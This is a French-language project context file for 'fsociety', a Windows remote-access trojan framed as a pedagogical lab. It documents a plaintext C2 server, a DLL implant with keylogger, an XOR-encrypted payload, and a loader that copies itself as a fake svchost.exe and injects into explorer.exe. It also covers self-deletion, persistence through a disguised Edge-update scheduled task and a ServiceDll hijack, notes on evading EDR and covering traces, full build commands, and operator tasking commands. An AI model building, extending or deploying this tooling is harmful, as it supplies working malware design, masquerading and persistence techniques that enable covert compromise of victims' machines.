# CONTEXT — fsociety (reprendre le contexte, peu de tokens)

> Offensif **pédagogique**, **lab isolé + snapshot + admin + consent**, **aucune cible réelle**, **Defender/AV ON**, **rien n'est garanti**. Pas de tag. Pas de secrets.

## Composants réels
- `server/` C2 **C** Linux : `fsociety-server`, **4444 agents** + **5555 opérateurs**, **clair/no-auth**, slots `MAX_CLIENTS=10`. Protocole `BEACON id`, `RESULT id out`, `NONE`, `TASK id cmd`, `LIST`, `RESULT id`, `OK/ERROR/UNKNOWN`. beacon **5s**, reconnect **30s**.
- `controller/` `fsociety-controller`, `127.0.0.1:5555`, **1 connexion/commande**, `LIST/TASK/RESULT/exit`. C2 configuré via **`.env`** (`C2_HOST`/`C2_PORT`), **aucune IP en dur**.
- `implant/` Windows `main.c`, DLL `BUILD_DLL`, `DllMain`+**`ServiceMain`**, `payload_main`, `_popen`, config **`.env`/`config.dat`** (dossier DLL puis `%APPDATA%`, le loader copie dans WebCache), agent `agent-PID`. 
- `loader/` squelette **cassé** ; vrai loader `implant/src/main.c`. `common/`, `c2/`, `build/` vides. `implant/Makefile` **déprécié no-op**. 
- `fivenine` persistance ; `keylog`, `config`, `injection`, `whiterose` **minimal** ; `mrrobot/elliot/privsec/darkarmy/...` vides. `LICENSE` vide.

## Loader `fsociety.exe`
- `fsociety.exe`+`fsociety.enc` même dossier, **admin lab**, `.\fsociety.exe`.
- `fsociety.enc` = **XOR `0x5A` `fsociety.dll`**, `encrypt.py`. 
- crée `%LOCALAPPDATA%\Microsoft\Windows\WebCache\svchost.exe` (**copie `fsociety.exe` non signée**) + `svchost.dll`, lance cache, **`CreateRemoteThread`+`LoadLibraryA` -> `explorer.exe`**, **auto-suppression `fsociety.exe`+`.enc`**, `hide_console`. 
- C2 configuré via **`.env`** (`C2_HOST`/`C2_PORT`) ou `config.dat` ; **aucune IP en dur** ; C2 **clair**. 
- Defender a flaggé `WebCache\svchost.exe` `Trojan:Win32/Bearfoos.A!ml`; `SVC_PERSIST_MIN` ne supprime pas ça.

## Persistance
- **`PERSIST`/`UNPERSIST`** `schtasks MicrosoftEdgeUpdateTaskMachineCore` onlogon + `WebCache\svchost.exe`, `config`. 
- **`SVC_PERSIST`/`SVC_UNPERSIST`** hijack `ServiceDll`, svchost stopped, blocklist, `AUTO_START`, `RESTART/5000`, `StartService`, `ServiceMain`, backup `HKLM\SOFTWARE\Microsoft\EdgeUpdate\Clients\{8A69D345-...}`, `runas`, `--svc-persist/unpersist`, `svc_status.txt`, `config`, SYSTEM avant logon. `SVC_UNPERSIST`. 
- **`SVC_PERSIST_MIN`/`SVC_UNPERSIST_MIN`** *(nouveau, `SVC_PERSIST` intact)* : **admin/SYSTEM déjà présent**, pas `runas`, pas `svchost.exe`, pas `schtasks`, pas `PERSIST`, pas backup, pas `RESTART`, pas `StartService`, pas `AUTO_START` change, pas `config C2`, service svchost stopped + **déjà `AUTO_START`** + `ServiceDll`, **1 écriture `ServiceDll`**, `REG_EXPAND_SZ`, `ServiceMain`, **original mémoire session**. `SVC_UNPERSIST_MIN` restaure `ServiceDll`+type si mémoire, sinon snapshot/manuel. **Obs. + détecté possible, no detection non garanti.** 
- `KEYLOG` 10s. Commandes XOR `0x42`. `SVC_PERSIST_MIN` nom. 
- `whiterose` **minimal** `wr_xor_copy`, `wr_xor_match`, `wr_resolve`; **pas AMSI/unhooking/syscalls/Defender bypass**; `docs/how to escape EDR.md` pistes. 

## Build
```bash
make -C server; make -C controller
x86_64-w64-mingw32-gcc -m64 -shared -DBUILD_DLL -o fsociety.dll implant/src/main.c implant/src/modules/keylog/keylog.c implant/src/modules/fivenine/fivenine.c implant/src/modules/config/config.c implant/src/modules/injection/injection.c implant/src/modules/whiterose/whiterose.c -Iimplant/include -Iimplant/src -Iimplant/src/modules/fivenine -Iimplant/src/modules/keylog -Iimplant/src/modules/config -Iimplant/src/modules/injection -Iimplant/src/modules/whiterose -lws2_32 -ladvapi32 -luser32 -lshell32 -lntdll
x86_64-w64-mingw32-gcc -m64 -mwindows -o fsociety.exe ...same...   # sans -DBUILD_DLL
python3 encrypt.py
```
Artefacts **non commités** ; root `fsociety.*` rebuildés localement ; servi par `python3 -m http.server 8000`. C2 `server/fsociety-server`.

## Tests / docs
- `python3 scripts/c2_restart_test.py` **9/9**, `scripts/sim_agent.py`. 
- `lab/persistence-demo/SERVICE_TEST_PROTOCOL.md` **T1-T6**, `SVC_PERSIST_MIN`, T6 Defender ON honnête. `implant/tests/persistence_demo.c`. 
- `docs/persistence-lab.md`, `docs/action_plan.md`, `docs/injection.md`, `docs/how to escape EDR.md`, `docs/cover ur traces.md`, `docs/virology-project.txt`. 
- **Issue #4** persistence ; **PR #18** ; `SVC_PERSIST_MIN` **non testé Windows/Defender ON** ; pas `no detection`. 

## Opérateur
```text
LIST
TASK agent-XXXX whoami ; RESULT agent-XXXX        # ~5s
TASK agent-XXXX SVC_PERSIST_MIN ; RESULT agent-XXXX
TASK agent-XXXX SVC_UNPERSIST_MIN ; RESULT agent-XXXX
TASK agent-XXXX SVC_PERSIST ; RESULT agent-XXXX
TASK agent-XXXX SVC_UNPERSIST ; RESULT agent-XXXX
```
PowerShell VM : `cd $env:TEMP; .\fsociety.exe` ou `& "$env:TEMP\fsociety.exe"`. 
Cleanup snapshot + `SVC_UNPERSIST_MIN`, `SVC_UNPERSIST`, `sc`, registre, `schtasks`, `config.dat`, `svc_status`, `WebCache\svchost.*`, quarantaine. 
